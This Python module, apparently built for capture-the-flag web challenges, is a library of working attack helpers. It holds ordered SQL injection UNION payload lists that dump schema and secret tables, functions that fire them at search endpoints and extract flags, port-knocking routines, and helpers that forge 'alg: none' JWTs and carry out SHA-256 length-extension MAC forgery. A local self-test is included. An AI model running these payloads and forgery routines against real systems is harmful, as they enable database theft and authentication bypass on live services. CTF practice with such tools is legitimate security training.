"""
weblib.py -- HTTP helpers for the web-ish challenges (SQL injection, port
knocking, token/HMAC attacks). Pure standard library (urllib); no requests
needed, though it will use it if present.

    import weblib as W
    print(W.sqli_search("http://host:50010/search", "Widget", ["' UNION SELECT 1,name from sqlite_master-- "]))
    W.port_knock_http("http://host", [9001, 9002, 9003], "/knock/{p}", "/flag")
"""

from __future__ import annotations
import json, re, socket, time, urllib.request, urllib.parse, urllib.error

FLAG_RE = re.compile(r"[A-Za-z0-9_]{2,15}\{[^}\n]{1,200}\}")


def find_flag(text):
    if isinstance(text, bytes):
        text = text.decode("latin-1", "replace")
    m = FLAG_RE.search(text or "")
    return m.group(0) if m else None


# =============================================================================
# raw HTTP
# =============================================================================

def request(url, method="GET", data=None, headers=None, timeout=15):
    """Minimal HTTP client. Returns (status, body_text). `data` is a str/bytes
    body; it is sent as-is (so you control the exact bytes, e.g. duplicate JSON
    keys). No redirect following surprises: urllib follows by default."""
    headers = dict(headers or {})
    body = data.encode() if isinstance(data, str) else data
    req = urllib.request.Request(url, data=body, method=method)
    for k, v in headers.items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("latin-1", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("latin-1", "replace")


def get(url, headers=None, timeout=15):
    return request(url, "GET", headers=headers, timeout=timeout)


def post(url, data, headers=None, timeout=15):
    return request(url, "POST", data=data, headers=headers, timeout=timeout)


def get_json(url, params=None, headers=None, timeout=15):
    if params:
        url = url + ("&" if "?" in url else "?") + urllib.parse.urlencode(params)
    status, body = get(url, headers=headers, timeout=timeout)
    try:
        return status, json.loads(body)
    except ValueError:
        return status, body


# =============================================================================
# SQL injection (search endpoint style)
# =============================================================================

# ordered payload templates; {c} is a placeholder for the column expression and
# {n} for the column count you pass in.
SQLI_DISCOVERY = [
    "' UNION SELECT name, sql FROM sqlite_master-- ",
    "' UNION SELECT group_concat(name), group_concat(sql) FROM sqlite_master-- ",
    "' UNION SELECT group_concat(sql), '' FROM sqlite_master WHERE type='table'-- ",
    "' UNION SELECT 1, group_concat(table_name) FROM information_schema.tables-- ",
    "' UNION SELECT 1, group_concat(column_name) FROM information_schema.columns-- ",
]

SQLI_FLAG = [
    "' UNION SELECT id, flag FROM secrets-- ",
    "' UNION SELECT 1, flag FROM secrets-- ",
    "' UNION SELECT flag, flag FROM secrets-- ",
    "' UNION SELECT group_concat(flag), '' FROM secrets-- ",
    "' UNION SELECT group_concat(flag), '' FROM flags-- ",
]


def sqli_search(search_url, q="Widget", payloads=None, param="q", timeout=15):
    """Fire `payloads` (or the built-in discovery list) at `<search_url>?<param>=`.

    Spaces are encoded as %20 (NOT +): some servers treat '+' literally or reset
    the connection. Returns a list of (payload, response_text)."""
    payloads = payloads or (SQLI_DISCOVERY + SQLI_FLAG)
    out = []
    for p in payloads:
        url = _q_url(search_url, param, q + p)
        try:
            status, body = get(url, timeout=timeout)
        except Exception as e:
            body = "ERR %s" % e
        out.append((p, body))
    return out


def _q_url(base, param, value):
    sep = "&" if "?" in base else "?"
    return base + sep + param + "=" + urllib.parse.quote(value, safe="")


def sqli_extract(search_url, expression, q="Widget", param="q", wrappers=None,
                 timeout=15):
    """Try a few UNION wrappers around `expression` and return the first response
    that contains data (not an error / empty list)."""
    wrappers = wrappers or [
        "' UNION SELECT id, %s FROM secrets-- ",
        "' UNION SELECT %s, %s FROM secrets-- ",
        "' UNION SELECT %s, '' FROM secrets-- ",
        "' UNION SELECT %s FROM secrets-- ",
    ]
    for w in wrappers:
        payload = w % ((expression,) * w.count("%s"))
        url = _q_url(search_url, param, q + payload)
        status, body = get(url, timeout=timeout)
        flag = find_flag(body)
        if flag:
            return flag, body, payload
        if body and "error" not in body.lower() and body.strip() not in ("[]", ""):
            return None, body, payload
    return None, None, None


# =============================================================================
# port knocking
# =============================================================================

def port_knock_http(base_url, ports, path_template="/knock/{p}", flag_path="/flag",
                    delay=0.05, timeout=10):
    """HTTP-based port knocking (the doorman challenge): GET /knock/<port> for each
    port in order, then GET the flag path immediately. `base_url` = http://host.
    Returns (status, flag_text)."""
    for p in ports:
        url = base_url.rstrip("/") + path_template.format(p=p)
        try:
            get(url, timeout=timeout)
        except Exception:
            pass          # the knock may answer with a connection error on purpose
        time.sleep(delay)
    status, body = get(base_url.rstrip("/") + flag_path, timeout=timeout)
    return status, body


def port_knock_tcp(host, ports, delay=0.2, syn_only=True):
    """TCP port knocking: open a connection (or just send a SYN) to each port in
    order. Use when knockd watches raw SYNs and the summary says `nc host port`."""
    for p in ports:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.5)
        try:
            s.connect((host, p))
        except Exception:
            pass
        finally:
            s.close()
        time.sleep(delay)


# =============================================================================
# token / MAC helpers (thin re-exports of advcrypto)
# =============================================================================

def import_tokens():
    import advcrypto as A
    return A


def jwt_none(payload):
    """Forge an `alg: none` JWT (verifiers that trust the header's alg)."""
    import advcrypto as A
    return A.jwt_forge_none(payload)


def jwt_hs256(payload, key):
    import advcrypto as A
    return A.jwt_hs256(payload, key if isinstance(key, bytes) else key.encode())


def length_extension(orig_msg, orig_digest, append, key_len):
    """SHA-256 length extension for `tag = sha256(secret || message)` MACs.
    Returns (forged_message, forged_tag, glue)."""
    import advcrypto as A
    return A.sha256_length_extension(orig_msg, orig_digest, append, key_len)


# =============================================================================
# self-test (offline: spins a tiny local HTTP server)
# =============================================================================

if __name__ == "__main__":
    import http.server, threading
    print("weblib self-test")

    class H(http.server.BaseHTTPRequestHandler):
        def log_message(self, *a):
            pass
        def do_GET(self):
            if self.path.startswith("/search"):
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b'{"products":[{"name":"Widget"}]}')
            elif self.path.startswith("/knock/"):
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"ok")
            elif self.path.startswith("/flag"):
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"cns{kn0ck_kn0ck}")
            else:
                self.send_response(404)
                self.end_headers()

    srv = http.server.HTTPServer(("127.0.0.1", 0), H)
    port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    base = "http://127.0.0.1:%d" % port
    status, body = get(base + "/search?q=Widget")
    assert status == 200 and "Widget" in body
    st, flag_body = port_knock_http(base, [9001, 9002, 9003], delay=0)
    assert "cns{kn0ck_kn0ck}" in flag_body, flag_body
    res = sqli_search(base + "/search", payloads=["' OR 1=1-- "])
    assert res and res[0][1]
    srv.shutdown()
    print("  all asserts passed")
